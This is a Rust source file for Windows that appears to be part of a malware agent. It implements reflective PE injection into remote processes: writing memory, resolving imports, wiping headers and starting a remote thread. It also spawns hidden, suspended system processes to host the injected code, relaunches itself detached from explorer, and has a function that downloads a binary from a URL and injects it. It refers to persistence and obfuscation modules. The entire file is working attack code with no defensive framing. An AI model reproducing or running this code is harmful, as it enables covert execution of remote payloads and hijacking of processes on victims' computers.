use std::os::windows::process::CommandExt;
use std::process::Command;

use windows_sys::Win32::Foundation::{CloseHandle, GetLastError, HANDLE, INVALID_HANDLE_VALUE, WAIT_OBJECT_0};
use windows_sys::Win32::System::Diagnostics::Debug::WriteProcessMemory;
use windows_sys::Win32::System::Diagnostics::ToolHelp::{
    CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS,
};
use windows_sys::Win32::System::LibraryLoader::{GetModuleHandleW, GetProcAddress, LoadLibraryA};
use windows_sys::Win32::System::Memory::{
    VirtualAllocEx, VirtualProtectEx, MEM_COMMIT, MEM_RESERVE, PAGE_EXECUTE_READ, PAGE_READONLY, PAGE_READWRITE,
};
use windows_sys::Win32::System::ProcessStatus::{
    EnumProcessModules, EnumProcessModulesEx, GetModuleBaseNameA, LIST_MODULES_64BIT,
};
use windows_sys::Win32::System::Threading::{
    CreateProcessW, CreateRemoteThread, GetCurrentProcessId, GetExitCodeThread, OpenProcess,
    WaitForSingleObject, CREATE_BREAKAWAY_FROM_JOB, CREATE_NEW_PROCESS_GROUP, CREATE_NO_WINDOW,
    CREATE_SUSPENDED, DETACHED_PROCESS, PROCESS_ALL_ACCESS, PROCESS_INFORMATION, STARTF_USESHOWWINDOW,
    STARTUPINFOW,
};
use windows_sys::Win32::UI::WindowsAndMessaging::SW_HIDE;

use crate::sync::heartbeat_tick;
use crate::util::{from_wide, jerr, wide};

fn r32(p: &[u8]) -> u32 {
    u32::from_le_bytes([p[0], p[1], p[2], p[3]])
}
fn r64(p: &[u8]) -> u64 {
    u64::from_le_bytes([p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7]])
}
fn w64(p: &mut [u8], v: u64) {
    p[..8].copy_from_slice(&v.to_le_bytes());
}
fn w32(p: &mut [u8], v: u32) {
    p[..4].copy_from_slice(&v.to_le_bytes());
}

fn remote_write(hp: HANDLE, dest: *mut u8, src: &[u8]) -> bool {
    unsafe {
        let mut wrote = 0usize;
        WriteProcessMemory(hp, dest as *const _, src.as_ptr() as *const _, src.len(), &mut wrote) != 0
            && wrote == src.len()
    }
}

fn remote_alloc(hp: HANDLE, n: usize, prot: u32) -> *mut u8 {
    unsafe { VirtualAllocEx(hp, std::ptr::null(), n, MEM_COMMIT | MEM_RESERVE, prot) as *mut u8 }
}

fn remote_protect(hp: HANDLE, p: *mut u8, n: usize, prot: u32) -> bool {
    unsafe {
        let mut old = 0u32;
        VirtualProtectEx(hp, p as *const _, n, prot, &mut old) != 0
    }
}

fn remote_thread(hp: HANDLE, start: *mut u8, arg: *mut u8) -> HANDLE {
    unsafe { CreateRemoteThread(hp, std::ptr::null(), 0, Some(std::mem::transmute(start)), arg as *const _, 0, std::ptr::null_mut()) }
}

fn remote_module(hp: HANDLE, dll: &str) -> *mut u8 {
    unsafe {
        let mut mods = [std::ptr::null_mut(); 384];
        let mut need = 0u32;
        if EnumProcessModulesEx(hp, mods.as_mut_ptr(), (mods.len() * std::mem::size_of_val(&mods[0])) as u32, &mut need, LIST_MODULES_64BIT)
            == 0
            && EnumProcessModules(hp, mods.as_mut_ptr(), (mods.len() * std::mem::size_of_val(&mods[0])) as u32, &mut need) == 0
        {
            return std::ptr::null_mut();
        }
        let n = (need as usize / std::mem::size_of_val(&mods[0])).min(384);
        let mut name = [0u8; 260];
        for i in 0..n {
            if GetModuleBaseNameA(hp, mods[i], name.as_mut_ptr(), 260) == 0 {
                continue;
            }
            let end = name.iter().position(|&c| c == 0).unwrap_or(name.len());
            let got = String::from_utf8_lossy(&name[..end]);
            if got.eq_ignore_ascii_case(dll) {
                return mods[i] as *mut u8;
            }
        }
        std::ptr::null_mut()
    }
}

fn remote_load_dll(hp: HANDLE, dll: &str) -> *mut u8 {
    let already = remote_module(hp, dll);
    if !already.is_null() {
        return already;
    }
    let wpath = wide(dll);
    let bytes = wpath.len() * 2;
    let remote = remote_alloc(hp, bytes, PAGE_READWRITE);
    if remote.is_null() {
        return std::ptr::null_mut();
    }
    let raw: &[u8] = unsafe { std::slice::from_raw_parts(wpath.as_ptr() as *const u8, bytes) };
    if !remote_write(hp, remote, raw) {
        return std::ptr::null_mut();
    }
    unsafe {
        let k32 = GetModuleHandleW(wide("kernel32.dll").as_ptr());
        let load = GetProcAddress(k32, b"LoadLibraryW\0".as_ptr());
        if load.is_none() {
            return std::ptr::null_mut();
        }
        let th = remote_thread(hp, load.unwrap() as *mut u8, remote);
        if th.is_null() {
            return std::ptr::null_mut();
        }
        WaitForSingleObject(th, 15000);
        let mut code = 0u32;
        GetExitCodeThread(th, &mut code);
        CloseHandle(th);
        remote_module(hp, dll)
    }
}

fn is_term_api(name: &str) -> bool {
    name.eq_ignore_ascii_case("ExitProcess")
        || name.eq_ignore_ascii_case("TerminateProcess")
        || name.eq_ignore_ascii_case("RtlExitUserProcess")
        || name.eq_ignore_ascii_case("NtTerminateProcess")
}

fn remote_proc(hp: HANDLE, dll: &str, name: Option<&str>, ord: u16, by_ord: bool) -> u64 {
    unsafe {
        let dllz = format!("{dll}\0");
        let mut local = GetModuleHandleW(wide(dll).as_ptr());
        if local.is_null() {
            local = LoadLibraryA(dllz.as_ptr());
        }
        if local.is_null() {
            return 0;
        }
        let lp = if by_ord {
            GetProcAddress(local, ord as *const u8)
        } else {
            let nz = format!("{}\0", name.unwrap_or(""));
            GetProcAddress(local, nz.as_ptr())
        };
        let Some(lp) = lp else {
            return 0;
        };
        let mut remote = remote_load_dll(hp, dll);
        if remote.is_null() {
            remote = local as *mut u8;
        }
        (lp as u64) - (local as u64) + (remote as u64)
    }
}

pub fn map_pe_image(pid: u32, raw: &[u8]) -> String {
    if pid == 0 || pid == unsafe { GetCurrentProcessId() } || raw.len() < 0x200 {
        return jerr("map.pe", "bad_args");
    }
    if raw[0] != b'M' || raw[1] != b'Z' {
        return jerr("map.pe", "not_pe");
    }
    let e_lfanew = i32::from_le_bytes([raw[0x3C], raw[0x3D], raw[0x3E], raw[0x3F]]) as usize;
    if e_lfanew + 0x18 + 0x70 > raw.len() {
        return jerr("map.pe", "trunc");
    }
    if &raw[e_lfanew..e_lfanew + 4] != b"PE\0\0" {
        return jerr("map.pe", "need_pe32plus");
    }
    let opt = e_lfanew + 24;
    let magic = u16::from_le_bytes([raw[opt], raw[opt + 1]]);
    if magic != 0x20B {
        return jerr("map.pe", "need_pe32plus");
    }
    let nsec = u16::from_le_bytes([raw[e_lfanew + 6], raw[e_lfanew + 7]]) as usize;
    let chars = u16::from_le_bytes([raw[e_lfanew + 22], raw[e_lfanew + 23]]);
    let opt_size = u16::from_le_bytes([raw[e_lfanew + 20], raw[e_lfanew + 21]]) as usize;
    let entry_rva = r32(&raw[opt + 16..]);
    let img_base = r64(&raw[opt + 24..]);
    let img_size = r32(&raw[opt + 56..]) as usize;
    let hdr_size = r32(&raw[opt + 60..]) as usize;
    let is_dll = (chars & 0x2000) != 0;
    if img_size < hdr_size || img_size > 64 * 1024 * 1024 {
        return jerr("map.pe", "size");
    }
    let mut img = vec![0u8; img_size];
    let copy_hdr = hdr_size.min(raw.len());
    img[..copy_hdr].copy_from_slice(&raw[..copy_hdr]);
    let sec0 = e_lfanew + 24 + opt_size;
    let mut secs: Vec<(u32, u32, u32, u32, u32)> = Vec::new();
    for i in 0..nsec {
        let s = sec0 + i * 40;
        if s + 40 > raw.len() {
            break;
        }
        let vsz = r32(&raw[s + 8..]);
        let va = r32(&raw[s + 12..]);
        let rsz = r32(&raw[s + 16..]);
        let ptr = r32(&raw[s + 20..]);
        let ch = r32(&raw[s + 36..]);
        secs.push((va, vsz, rsz, ptr, ch));
        let mut sz = rsz;
        if sz > vsz && vsz != 0 {
            sz = vsz;
        }
        let va = va as usize;
        if va >= img_size {
            continue;
        }
        if va + sz as usize > img_size {
            sz = (img_size - va) as u32;
        }
        let ptr = ptr as usize;
        if ptr + sz as usize > raw.len() {
            if ptr >= raw.len() {
                continue;
            }
            sz = (raw.len() - ptr) as u32;
        }
        img[va..va + sz as usize].copy_from_slice(&raw[ptr..ptr + sz as usize]);
    }
    heartbeat_tick();
    let hp = unsafe { OpenProcess(PROCESS_ALL_ACCESS, 0, pid) };
    if hp.is_null() {
        return jerr("map.pe", "open");
    }
    let remote_base = remote_alloc(hp, img_size, PAGE_READWRITE);
    if remote_base.is_null() {
        unsafe { CloseHandle(hp) };
        return jerr("map.pe", "alloc");
    }
    let new_base = remote_base as u64;
    let delta = new_base as i64 - img_base as i64;
    let dd_rel_va = r32(&raw[opt + 0x98..]) as usize;
    let dd_rel_sz = r32(&raw[opt + 0x9C..]) as usize;
    if delta != 0 && dd_rel_va != 0 && dd_rel_sz != 0 {
        let mut off = dd_rel_va;
        let mut end = off + dd_rel_sz;
        if end > img_size {
            end = img_size;
        }
        while off + 8 <= end {
            let va = r32(&img[off..]) as usize;
            let block = r32(&img[off + 4..]) as usize;
            if block < 8 {
                break;
            }
            let entries = (block - 8) / 2;
            let mut p = off + 8;
            for _ in 0..entries {
                if p + 2 > end {
                    break;
                }
                let ent = u16::from_le_bytes([img[p], img[p + 1]]);
                p += 2;
                let typ = ent >> 12;
                let rel = va + (ent & 0xFFF) as usize;
                if typ == 10 && rel + 8 <= img_size {
                    let v = r64(&img[rel..]) as i64 + delta;
                    w64(&mut img[rel..], v as u64);
                } else if typ == 3 && rel + 4 <= img_size {
                    let v = r32(&img[rel..]) as i32 + delta as i32;
                    w32(&mut img[rel..], v as u32);
                }
            }
            off += block;
        }
    }
    let dd_imp_va = r32(&raw[opt + 0x78..]) as usize;
    let dd_imp_sz = r32(&raw[opt + 0x7C..]) as usize;
    if dd_imp_va != 0 && dd_imp_sz != 0 {
        let mut off = dd_imp_va;
        while off + 20 <= img_size {
            let orig = r32(&img[off..]);
            let name_rva = r32(&img[off + 12..]) as usize;
            let first = r32(&img[off + 16..]);
            if orig == 0 && name_rva == 0 && first == 0 {
                break;
            }
            let dll = if name_rva < img_size {
                let sl = &img[name_rva..];
                let n = sl.iter().position(|&c| c == 0).unwrap_or(0);
                String::from_utf8_lossy(&sl[..n]).into_owned()
            } else {
                String::new()
            };
            let mut thunk = if orig != 0 { orig } else { first } as usize;
            let mut iat = first as usize;
            while thunk + 8 <= img_size && iat + 8 <= img_size {
                let entry = r64(&img[thunk..]);
                if entry == 0 {
                    break;
                }
                let resolved = if entry & 0x8000_0000_0000_0000 != 0 {
                    remote_proc(hp, &dll, None, (entry & 0xFFFF) as u16, true)
                } else {
                    let hint = (entry as u32 as usize) + 2;
                    let fnm = if hint < img_size {
                        let sl = &img[hint..];
                        let n = sl.iter().position(|&c| c == 0).unwrap_or(0);
                        String::from_utf8_lossy(&sl[..n]).into_owned()
                    } else {
                        String::new()
                    };
                    if is_term_api(&fnm) {
                        remote_proc(hp, "kernel32.dll", Some("ExitThread"), 0, false)
                    } else {
                        remote_proc(hp, &dll, Some(&fnm), 0, false)
                    }
                };
                if resolved == 0 {
                    unsafe { CloseHandle(hp) };
                    return jerr("map.pe", "iat");
                }
                w64(&mut img[iat..], resolved);
                thunk += 8;
                iat += 8;
            }
            off += 20;
        }
    }
    if !remote_write(hp, remote_base, &img) {
        unsafe { CloseHandle(hp) };
        return jerr("map.pe", "write");
    }
    let mut wipe = hdr_size;
    if let Some(&(va, _, _, _, _)) = secs.first() {
        if va != 0 && (va as usize) < wipe {
            wipe = va as usize;
        }
    }
    if wipe > 16 {
        let z = vec![0u8; wipe];
        remote_write(hp, remote_base, &z);
    }
    for &(va, vsz, rsz, _, ch) in &secs {
        let x = (ch & 0x2000_0000) != 0;
        let w = (ch & 0x8000_0000) != 0;
        let r = (ch & 0x4000_0000) != 0;
        let prot = if x {
            PAGE_EXECUTE_READ
        } else if w {
            PAGE_READWRITE
        } else if r {
            PAGE_READONLY
        } else {
            PAGE_READONLY
        };
        let vsz = if vsz != 0 { vsz } else { rsz };
        if vsz != 0 {
            remote_protect(hp, unsafe { remote_base.add(va as usize) }, vsz as usize, prot);
        }
    }
    let mut start = unsafe { remote_base.add(entry_rva as usize) };
    let mut arg = if is_dll { remote_base } else { std::ptr::null_mut() };
    if is_dll {
        let mut stub = [
            0x48u8, 0xB9, 0, 0, 0, 0, 0, 0, 0, 0, 0x48, 0xC7, 0xC2, 0x01, 0x00, 0x00, 0x00, 0x4D, 0x31, 0xC0, 0x48,
            0xB8, 0, 0, 0, 0, 0, 0, 0, 0, 0xFF, 0xE0,
        ];
        w64(&mut stub[2..], new_base);
        w64(&mut stub[22..], new_base + entry_rva as u64);
        let rstub = remote_alloc(hp, stub.len(), PAGE_READWRITE);
        if rstub.is_null() || !remote_write(hp, rstub, &stub) {
            unsafe { CloseHandle(hp) };
            return jerr("map.pe", "stub");
        }
        remote_protect(hp, rstub, stub.len(), PAGE_EXECUTE_READ);
        start = rstub;
        arg = std::ptr::null_mut();
    }
    heartbeat_tick();
    let th = remote_thread(hp, start, arg);
    unsafe { CloseHandle(hp) };
    if th.is_null() {
        return jerr("map.pe", "thread");
    }
    unsafe { CloseHandle(th) };
    format!("{{\"ok\":1,\"op\":\"map.pe\",\"pid\":{pid},\"base\":\"0x{new_base:x}\"}}")
}

pub fn host_pid() -> u32 {
    let hosts = [
        r"C:\Windows\System32\dllhost.exe",
        r"C:\Windows\System32\RuntimeBroker.exe",
        r"C:\Windows\System32\WerFault.exe",
        r"C:\Windows\System32\notepad.exe",
    ];
    for host in hosts {
        let mut si: STARTUPINFOW = unsafe { std::mem::zeroed() };
        si.cb = std::mem::size_of::<STARTUPINFOW>() as u32;
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE as u16;
        let mut pi: PROCESS_INFORMATION = unsafe { std::mem::zeroed() };
        let w = wide(host);
        let flags = CREATE_SUSPENDED | CREATE_NO_WINDOW | DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP;
        unsafe {
            let mut ok = CreateProcessW(
                w.as_ptr(),
                std::ptr::null_mut(),
                std::ptr::null(),
                std::ptr::null(),
                0,
                flags | CREATE_BREAKAWAY_FROM_JOB,
                std::ptr::null(),
                std::ptr::null(),
                &mut si,
                &mut pi,
            );
            if ok == 0 {
                ok = CreateProcessW(
                    w.as_ptr(),
                    std::ptr::null_mut(),
                    std::ptr::null(),
                    std::ptr::null(),
                    0,
                    flags,
                    std::ptr::null(),
                    std::ptr::null(),
                    &mut si,
                    &mut pi,
                );
            }
            if ok == 0 {
                continue;
            }
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            if pi.dwProcessId != 0 && pi.dwProcessId != GetCurrentProcessId() {
                return pi.dwProcessId;
            }
        }
    }
    0
}

pub fn detach_shell() {
    crate::morph::cff_enter();
    use std::sync::atomic::{AtomicBool, Ordering};
    static ONCE: AtomicBool = AtomicBool::new(false);
    if ONCE.swap(true, Ordering::SeqCst) {
        return;
    }
    unsafe {
        let self_pid = GetCurrentProcessId();
        let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snap == INVALID_HANDLE_VALUE {
            return;
        }
        let mut pe: PROCESSENTRY32W = std::mem::zeroed();
        pe.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
        let mut parent = 0u32;
        if Process32FirstW(snap, &mut pe) != 0 {
            loop {
                if pe.th32ProcessID == self_pid {
                    parent = pe.th32ParentProcessID;
                    break;
                }
                if Process32NextW(snap, &mut pe) == 0 {
                    break;
                }
            }
        }
        let mut parent_name = String::new();
        if parent != 0 && Process32FirstW(snap, &mut pe) != 0 {
            loop {
                if pe.th32ProcessID == parent {
                    parent_name = from_wide(&pe.szExeFile);
                    break;
                }
                if Process32NextW(snap, &mut pe) == 0 {
                    break;
                }
            }
        }
        CloseHandle(snap);
        if !parent_name.eq_ignore_ascii_case("explorer.exe") {
            return;
        }
        let selfp = crate::persist::agent_self_path();
        if selfp.is_empty() {
            return;
        }
        let _ = Command::new(&selfp)
            .creation_flags(CREATE_NO_WINDOW | DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP)
            .spawn();
        std::process::exit(0);
    }
}

pub fn inject_from_url(op: &str, pid: u32, url: &str) -> String {
    if url.is_empty() || pid == 0 {
        return jerr(op, "bad_args");
    }
    let Some(bin) = crate::http::get_bin(url) else {
        return jerr(op, "download");
    };
    if op == "map.pe" {
        map_pe_image(pid, &bin)
    } else {
        jerr(op, "unknown")
    }
}

#[allow(dead_code)]
fn _wait_ok() {
    let _ = WAIT_OBJECT_0;
    let _ = GetLastError;
}
